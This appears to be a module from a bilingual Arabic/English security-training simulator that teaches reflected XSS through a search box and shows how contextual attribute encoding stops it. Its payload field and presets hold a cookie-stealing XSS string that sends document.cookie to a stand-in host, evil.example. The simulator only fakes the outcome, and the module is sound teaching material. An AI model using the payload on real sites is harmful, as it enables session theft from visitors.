// المحطة 5 — XSS منعكس (Reflected) في خانة البحث.
// الفكرة: اللي بتبعته بيرجع في نفس الرد. لينك واحد جاهز بيبعت كوكي الضحية للمهاجم.
// الدفاع: ترميز حسب السياق (سمة HTML هنا) — علامة الاقتباس نفسها تتحوّل.
SEC.define({
  num: 5, cat: 'web', icon: SEC.ICON.web,
  title: { ar: 'XSS منعكس: لينك بحث واحد يسرق الجلسة', en: 'Reflected XSS: one search link takes the session' },
  subtitle: { ar: 'كلمتك بترجع في الرد كما هي', en: 'your word comes back in the reply, verbatim' },
  card: {
    ar: 'خانة البحث بتحط النص جوه سمة value بدون ترميز. لينك فيه "> و<img onerror> بيخرج من السمة وينفّذ كودًا في متصفح اللي يفتحه.',
    en: 'The search box drops your text into a value attribute without encoding. A link carrying "> and an img onerror breaks out of the attribute and runs code in whoever opens it.'
  },
  fact: {
    ar: 'الكود: <code>&lt;input name="q" value="$q"&gt;</code>. لما q يكون "><img src=x onerror=…>، الاقتباس بيقفل السمة، و> بيقفل الوسم، والوسم الجديد بيتنفّذ. الرد نفسه هو الحمولة، فمفيش حاجة اتخزنت — ومع كده الضحية بتنفّذ الكود.',
    en: 'The code is <code>&lt;input name="q" value="$q"&gt;</code>. When q is "><img src=x onerror=…>, the quote closes the attribute, > closes the tag, and the new tag executes. The response itself is the payload, nothing is stored, and the victim still runs the code.'
  },
  tryThis: {
    ar: 'شغّل الحمولة وشوفها خارجة من السمة جوه HTML الرد. بعدها فعّل الدفاع: " بتبقى &quot; و< بتبقى &lt;، فاللينك بيتعرض كنص والبحث بيرجع صفر نتائج.',
    en: 'Run the payload and watch it break out of the attribute inside the response HTML. Then switch the defence on: " becomes &quot; and < becomes &lt;, so the link displays as text and the search returns nothing.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> الترميز بيتبع <b>مكان</b> النص مش نوعه: نص داخل سمة HTML بيتعمله ترميز للاقتباسات، ونص داخل سكربت بيتعمله ترميز مختلف. ترميز واحد لكل الأماكن = ثغرة مضمونة.',
    en: '<b>Takeaway:</b> encoding follows the <b>position</b> of the text, not its kind: text inside an HTML attribute needs quote encoding, text inside a script needs a different encoding. One encoder for every position is a guaranteed hole.'
  },
  source: { label: 'OWASP Cheat Sheet — Cross Site Scripting Prevention', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' },
  mitre: 'T1059.007',
  target: {
    name: { ar: 'متجر نور — نتائج البحث', en: 'Noor Shop — search results' },
    url: 'https://shop.example/search?q=',
    stack: { ar: 'PHP 8.3، القالب يحقن q داخل سمة value', en: 'PHP 8.3, the template injects q into a value attribute' },
    holds: { ar: 'جلسة الزائر وكوكي التتبّع', en: 'the visitor session and tracking cookie' }
  },
  control: {
    name: { ar: 'ترميز حسب السياق (سمة HTML)', en: 'Contextual encoding (HTML attribute)' },
    layer: { ar: 'طبقة العرض', en: 'the rendering layer' },
    how: {
      ar: 'قبل الطباعة داخل سمة: " تصبح &quot; و\' تصبح &#x27; و< تصبح &lt; و> تصبح &gt;. الاقتباس ما بيقفلش السمة، فالوسم كله يبقى نصًا داخل الخانة.',
      en: 'Before printing inside an attribute: " becomes &quot;, \' becomes &#x27;, < becomes &lt;, > becomes &gt;. The quote no longer closes the attribute, so the whole tag becomes text inside the box.'
    }
  },
  payload: {
    label: { ar: 'نص البحث q', en: 'the q search text' },
    value: "\"><img src=x onerror=fetch('//evil.example/s?c='+document.cookie)>",
    presets: [
      { label: { ar: 'كسر السمة', en: 'break the attribute' }, value: "\"><img src=x onerror=fetch('//evil.example/s?c='+document.cookie)>" },
      { label: 'svg onload', value: "\"><svg onload=alert(document.domain)>" },
      { label: { ar: 'بحث عادي', en: 'ordinary search' }, value: 'كوبايات' }
    ]
  },
  metrics: [
    { key: 'out', label: { ar: 'خرج من السمة', en: 'broke out' } },
    { key: 'esc', label: { ar: 'حروف مُرمّزة', en: 'characters encoded' } },
    { key: 'hit', label: { ar: 'وصل للمهاجم', en: 'reached attacker' } }
  ],
  run: function (p) {
    var pl = (p.payload || '').trim();
    var breaks = /">|<svg|onerror\s*=/i.test(pl);
    var enc = pl.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#x27;');
    var encCount = (pl.match(/[<>"']/g) || []).length;
    var lines = [], verdict, state = [], metrics;

    if (!p.defended) {
      lines.push({ k: 'req', t: 'GET /search?q=' + encodeURIComponent(pl) + ' HTTP/1.1' });
      lines.push({ k: 'res', t: 'HTTP/1.1 200 OK  (content-length: 9,120)' });
      lines.push({ k: 'res', t: '<input name="q" value="' + pl + '">' });
      if (breaks) {
        lines.push({ k: 'log', t: 'browser  attribute closed by " → <img> parsed → onerror fired' });
        lines.push({ k: 'log', t: 'attacker  GET /s?c=sid%3Dp7d2…  200  ← the cookie arrived' });
        lines.push({ k: 'note', t: { ar: 'الخادم ما عملش حاجة غلط: هو بس رجّع اللي اتبعتله. المتصفح هو اللي نفّذ.', en: 'The server did nothing wrong: it returned what it was sent. The browser is what executed it.' } });
        verdict = { ok: true, text: { ar: 'الحمولة خرجت من السمة واتنفّذت في متصفح الضحية، والكوكي وصلت للمهاجم.', en: 'The payload escaped the attribute and ran in the victim\'s browser; the cookie reached the attacker.' } };
        state = [
          { k: 'response_html', v: '<input name="q" value=""><img src=x onerror=fetch(\'//evil.example/s?c=\'+document.cookie)>">' },
          { k: 'executed', v: 'img.onerror → fetch(//evil.example/s?c=…)' },
          { k: 'victim_cookie', v: 'sid=p7d2c9e4…' },
          { k: 'attacker_log', v: '203.0.113.44 GET /s?c=sid%3Dp7d2c9e4… 200' }
        ];
        metrics = { out: '✔', esc: '0', hit: '✔' };
      } else {
        lines.push({ k: 'res', t: '3 results: cup, ceramic cup, cup set' });
        lines.push({ k: 'note', t: { ar: 'نص عادي بدون رموز HTML: ما خرجش من السمة. الحقن محتاج اقتباس أو وسم.', en: 'Plain text with no HTML characters: it never left the attribute. Injection needs a quote or a tag.' } });
        verdict = { ok: false, text: { ar: 'نص عادي: اتعرض داخل الخانة زي أي بحث.', en: 'Plain text: it displayed inside the box like any search.' } };
        state = [{ k: 'response_html', v: '<input name="q" value="' + pl + '">' }];
        metrics = { out: '—', esc: '0', hit: '—' };
      }
    } else {
      lines.push({ k: 'req', t: 'GET /search?q=' + encodeURIComponent(pl) + ' HTTP/1.1' });
      lines.push({ k: 'res', t: 'HTTP/1.1 200 OK' });
      lines.push({ k: 'res', t: '<input name="q" value="' + enc + '">' });
      lines.push({ k: 'log', t: 'app  html_attr_encode(q) — ' + encCount + ' characters encoded' });
      lines.push({ k: 'res', t: 'search results: 0 — no product by that name' });
      lines.push({ k: 'note', t: { ar: 'المتصفح شاف السمة مقفولة صح، والحمولة بقت نصًا ظاهرًا جوه الخانة.', en: 'The browser saw the attribute closed properly, and the payload became visible text inside the box.' } });
      verdict = { ok: false, text: { ar: 'الاقتباس والرموز اتحوّلت لنصوص، فالحمولة اتعرضت ولم تتنفّذ.', en: 'Quotes and angle brackets became text, so the payload displayed without executing.' } };
      state = [
        { k: 'response_html', v: '<input name="q" value="&quot;&gt;&lt;img src=x onerror=…&gt;">' },
        { k: 'encoded_chars', v: String(encCount) },
        { k: 'executed', v: 'none' },
        { k: 'attacker_log', v: '(empty)' }
      ];
      metrics = { out: '—', esc: String(encCount), hit: '—' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
